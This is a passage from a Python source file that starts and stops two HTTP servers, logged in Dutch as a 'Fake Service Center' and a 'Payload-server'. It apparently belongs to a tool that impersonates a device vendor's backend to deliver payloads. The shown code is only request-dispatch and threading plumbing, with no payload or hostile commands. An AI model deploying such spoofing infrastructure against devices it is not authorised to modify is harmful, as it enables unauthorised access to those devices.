                    self.client_address[0],
                    is_selftest=is_selftest,
                    user_agent=(self.headers.get("User-Agent") or "").strip(),
                    host_header=(self.headers.get("Host") or "").strip(),
                )
                self._send_bytes(code, ctype, data)

            def do_DELETE(self):
                is_selftest = self.headers.get("X-Toon-SelfTest") == "1"
                code, ctype, data = runtime.dispatch_service_center(
                    "DELETE",
                    self.path,
                    "",
                    self.client_address[0],
                    is_selftest=is_selftest,
                    user_agent=(self.headers.get("User-Agent") or "").strip(),
                    host_header=(self.headers.get("Host") or "").strip(),
                )
                self._send_bytes(code, ctype, data)

            def do_POST(self):
                is_selftest = self.headers.get("X-Toon-SelfTest") == "1"
                ok, body = self._read_body()
                if not ok:
                    return
                code, ctype, data = runtime.dispatch_service_center(
                    "POST",
                    self.path,
                    body,
                    self.client_address[0],
                    is_selftest=is_selftest,
                    user_agent=(self.headers.get("User-Agent") or "").strip(),
                    host_header=(self.headers.get("Host") or "").strip(),
                )
                self._send_bytes(code, ctype, data)

        class PayloadHandler(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def log_message(self, format, *args):
                pass

            def setup(self):
                super().setup()
                self.connection.settimeout(10.0)

            def do_GET(self):
                _serve_payload_get(self)

        shared_payload_port = self._shares_sc_port
        sc_server: ThreadingHTTPServer | None = None
        pl_server: ThreadingHTTPServer | None = None
        try:
            sc_server = _ReusableDaemonHTTPServer(
                (self.listen_ip, self.service_center_port), ServiceCenterHandler
            )
            if not shared_payload_port:
                pl_server = _ReusableDaemonHTTPServer(
                    (self.payload_listen_ip, self.payload_port), PayloadHandler
                )
        except OSError:
            if sc_server is not None:
                try:
                    sc_server.server_close()
                except OSError:
                    pass
            if pl_server is not None:
                try:
                    pl_server.server_close()
                except OSError:
                    pass
            raise

        sc_thread = threading.Thread(
            target=sc_server.serve_forever, name="ToonServiceCenterHTTP", daemon=True
        )
        pl_thread = (
            threading.Thread(
                target=pl_server.serve_forever, name="ToonPayloadHTTP", daemon=True
            )
            if pl_server is not None
            else None
        )

        with self._lock:
            self._sc_server = sc_server
            self._pl_server = pl_server
            self._sc_thread = sc_thread
            self._pl_thread = pl_thread

        sc_thread.start()
        if pl_thread is not None and pl_server is not None:
            pl_thread.start()
            self.log(f"Fake Service Center actief op {self.listen_ip}:{sc_server.server_port}")
            self.log(f"Payload-server actief op {self.payload_listen_ip}:{pl_server.server_port}")
        else:
            self.log(
                f"Fake Service Center + Payload-server actief op {self.listen_ip}:{sc_server.server_port}"
            )

    def stop(self) -> None:
        with self._lock:
            sc_server = self._sc_server
            pl_server = self._pl_server
            sc_thread = self._sc_thread
            pl_thread = self._pl_thread
            self._sc_server = None
            self._pl_server = None
            self._sc_thread = None
            self._pl_thread = None

        for srv in (sc_server, pl_server):
            if srv is not None:
                try:
                    srv.shutdown()
                    srv.server_close()
                except OSError as exc:
                    self.log(f"Waarschuwing bij stoppen HTTP-server: {exc}")

        for thr in (sc_thread, pl_thread):
            if thr is not None and thr.is_alive() and threading.current_thread() is not thr:
                thr.join(timeout=2.0)

        self.log("HTTP-servers gestopt.")
